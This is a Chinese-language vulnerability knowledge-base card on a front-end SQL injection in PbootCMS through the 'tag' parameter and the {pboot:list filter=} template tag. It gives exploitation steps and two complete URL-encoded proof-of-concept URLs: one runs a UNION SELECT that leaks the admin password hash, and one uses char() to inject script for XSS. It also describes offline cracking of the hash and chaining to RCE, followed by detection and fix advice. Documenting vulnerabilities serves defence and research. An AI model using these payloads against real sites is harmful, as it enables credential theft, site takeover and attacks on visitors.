---
id: web-generic-sqli-pbootcms-tag-list-filter-union-admin-hash
title: PbootCMS 前台 tag 参数注入 {pboot:list filter=} 标签：未转义左值闭合括号 UNION SELECT 读后台密码哈希，char() 变体打 XSS
type: scenario
domain: web
path: web/generic/sqli
technique: pbootcms-tag-list-filter-unclosed-paren-union-sqli
tags:
- sqli
- php
- pbootcms
- cms
- template-tag
- union
- sqlite
- mysql
- xss
cve: []
severity: high
confidence: high
affected_versions: PbootCMS 3.2.10（GitHub 最新版）与 3.2.5（Gitee 最新版），原文实测均可利用
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1020
  verified_at: '2026-12-10T02:42:52+08:00'
  notes: 已对照原文与图01/02核对：tag参数经parserPositionLabel进入模板、{pboot:list filter=}左值未转义拼入where、右值escape_string、scode=123走page=false分支、UNION 29列读ay_user.password、SQLite用char()构造XSS，PoC URL与原文逐字一致；版本原文明确写github 3.2.10与gitee 3.2.5实测可利用，affected_versions保留正确；无sources/URL；未实测PoC
url: /docs/web/generic/sqli/web-generic-sqli-pbootcms-tag-list-filter-union-admin-hash/
draft: false
kb_aliases:
- PbootCMS 前台 SQL 注入
- PbootCMS tag 参数注入
- pboot:list filter 注入
- pbootcms sql injection
- PbootCMS char() XSS
- PbootCMS ay_user 密码哈希泄露
---

## 一句话结论

PbootCMS 前台 `tag` 请求参数会作为模板内容参与 `{pboot:list}` 标签解析；标签 `filter` 参数按 `|` 拆成两半后，左半部分被原样拼进 SQL 的 `WHERE` 子句。攻击者用 `1=2)` 闭合 `WHERE(...)` 的括号，再 `UNION SELECT` 补齐字段数并用 `--`（MySQL 用 `#`）注释掉剩余 SQL，即可匿名读取 `ay_user` 等任意表数据；把 UNION 列改为 SQLite `char()` 拼出的 `<script>` 字符串即变成 XSS。

## 原理

- **入口与模板拼接**：`apps/home/controller/TagController.php` 的 `index()` 在非兼容模式接受地址第二参数（`$_GET['tag'] = RVAR`），正常访问 `/index.php?p=tag&tag=xxx`，但直接请求 `/index.php?tag=xxx`（或经 `IndexController` 的 `empty()` 分支）也会进入该控制器。随后 `parserPositionLabel`/`parserSpecialPageSortLabel` 会把 `get('tag')` 的值拼进页面内容。
- **标签解析把参数送进 SQL**：`parserAfter()->parserListLabel()` 用正则 `/\{pboot:list(\s+[^}]+)?\}([\s\S]*?)\{\/pboot:list\}/` 提取页面内容中的 `{pboot:list ...}` 标签，`parserParam` 解析出 `filter` 等参数。`filter` 值先按 `|` 拆成 `[左值, 右值]`，右值再按 `,` 拆分并逐项 `escape_string()` 后拼成 `左值='转义值'`；**左值 `$filter[0]` 完全未转义**，直接进入 `$where1`。
- **SQL 拼接位置**：`Model::getList()` 在带 `scode` 标签参数时走 `else` 分支（`page=false`），把 `$filter` 作为 `->where($filter, 'OR')` 传入，最终 SQL 形如
  `... WHERE(a.scode in ('123') OR a.subscode='123') AND(a.status=1 AND d.type=2 AND a.date<...) AND(1=2)UNION/**/SELECT/**/...--/**/ like '%123%') ORDER BY ... LIMIT 15 OFFSET 0`。
  其中 `1=2)` 提前闭合 `AND(...)` 分组，`UNION SELECT` 返回与原查询相同的 29 列，`--/**/` 注释掉末尾的 `like '%123%'` 等残留。
- **为什么能读密码**：UNION 的某一列被替换为 `(select/**/password/**/from/**/ay_user/**/limit/**/0,1)`，该值随列表渲染输出（如 `[list:link]` 的链接文本），页面即回显 `ay_user` 表首行密码哈希（PbootCMS 为 `md5(md5(明文))` 无盐哈希，可离线破解后登录后台）。
- **为什么输入过滤拦不住**：请求参数虽经过 `escape_string()`（`htmlspecialchars` + `addslashes`），但载荷需要的字符如 `)`、`|`、`,`、`/**/`、`--` 均不在被转义集合内，且真正的注入点是模板标签 `filter` 的 **左值**，`escape_string` 只作用于逗号分隔后的右值。

## 触发条件

- 目标为 PbootCMS 前台，`tag` 参数可直达 `TagController`（默认规则下 `/index.php?tag=...` 即可）。
- URL 规则允许直接传 `tag` 参数（或兼容模式下路径第二段被写入 `$_GET['tag']`）。
- 模板 `tags.html` 存在并被解析（默认存在）。
- 数据库为默认 SQLite（注释用 `--/**/`）或 MySQL（注释改 `#`）；UNION 列数需与 `ay_content` 联表查询的字段数（29）一致。

## 利用步骤

1. 确认入口：请求 `/index.php?tag=cccc`，页面正常渲染说明 tag 值进入模板解析。
2. 构造带 `{pboot:list}` 标签的 URL 编码载荷：`tag=xxx:{pboot:list filter=1=2)UNION/**/SELECT/**/...|123 scode=123}[list:link link=asd]{/pboot:list}`；`scode=123` 必须存在，否则 `parserListLabel` 内 `continue` 不进入 SQL 分支。
3. UNION SELECT 补齐 29 列，把第 6 列换成 `(select/**/password/**/from/**/ay_user/**/limit/**/0,1)`，其余列填数字，末尾 `--/**/` 注释。
4. 发送请求，页面中 `[list:link]` 位置回显密码哈希；离线破解哈希（或直接拖库）后登录后台。
5. XSS 变体：把该列换成 `(select/**/char(34,62,60,...))` 构造脚本字符串，响应页面执行脚本。

## PoC

```text
# SQLi（SQLite 默认库；MySQL 将 --/**/ 换成 #）
http://target/index.php?tag=ccc%3A%7Bpboot%3Alist%20filter%3D1%3D2)UNION%2F**%2FSELECT%2F**%2F1%2C2%2C3%2C4%2C5%2C(select%2F**%2Fpassword%2F**%2Ffrom%2F**%2Fay_user)%2C7%2C8%2C9%2C10%2C11%2C12%2C13%2C14%2C15%2C16%2C17%2C18%2C19%2C20%2C21%2C22%2C23%2C24%2C25%2C26%2C27%2C28%2C29%2F**%2F--%2F**%2F%7C123%20scode%3D123%7D%5Blist%3Alink%20link%3Dasd%5D%7B%2Fpboot%3Alist%7D
```

```text
# XSS 变体：char() 拼出 "><script>alert(1)</script><"
http://target/index.php?tag=xxx%3A%7Bpboot%3Alist%20filter%3D1%3D2)UNION%2F**%2FSELECT%2F**%2F1%2C2%2C3%2C4%2C5%2C(select%2F**%2Fchar(34%2C62%2C60%2C115%2C99%2C114%2C105%2C112%2C116%2C62%2C97%2C108%2C101%2C114%2C116%2C40%2C49%2C41%2C60%2C47%2C115%2C99%2C114%2C105%2C112%2C116%2C62%2C60%2C34))%2C7%2C8%2C9%2C10%2C11%2C12%2C13%2C14%2C15%2C16%2C17%2C18%2C19%2C20%2C21%2C22%2C23%2C24%2C25%2C26%2C27%2C28%2C29%2F**%2F--%2F**%2F%7C123%20scode%3D123%7D%5Blist%3Alink%20link%3Dasd%5D%7B%2Fpboot%3Alist%7D
```

## 变体与关联

- 变体：UNION 列可换成任意表/字段（如管理员用户名、配置项），不限于 `ay_user.password`。
- 变体：SQLite 无 `unhex`，原文用 `char()` 直接把 ASCII 码拼成脚本字符串，从而绕过请求侧 `htmlspecialchars`；MySQL 环境可改用十六进制字面量。
- 变体：同一注入点也可用于布尔/时间盲注，不一定回显。
- 关联：读到的 `ay_user` 密码哈希（`md5(md5())` 无盐）可离线破解后结合后台模板/缓存写入点继续 RCE（见后台统计代码写入编译缓存执行 PHP 的场景卡）。

## 检测与防御

- 检测：请求参数中出现 `{pboot:list`、`{pboot:` 等模板标签字样，伴随 `UNION`、`/**/`、`--`、`char(`、`select` 等 SQL 关键字；WAF/日志按 URL 解码后再匹配。
- 检测：`tag` 参数值长度异常、包含 `}`/`{` 与 SQL 注释符组合。
- 修复：升级到修复版本；对模板标签参数做严格白名单/转义，`filter` 左右两侧都需转义或参数化；不允许用户输入进入模板解析与 SQL 拼接。
- 加固：数据库账号最小权限；后台强制强口令（哈希可破解场景下尤其重要）；对 `tag` 路由增加长度/字符限制。
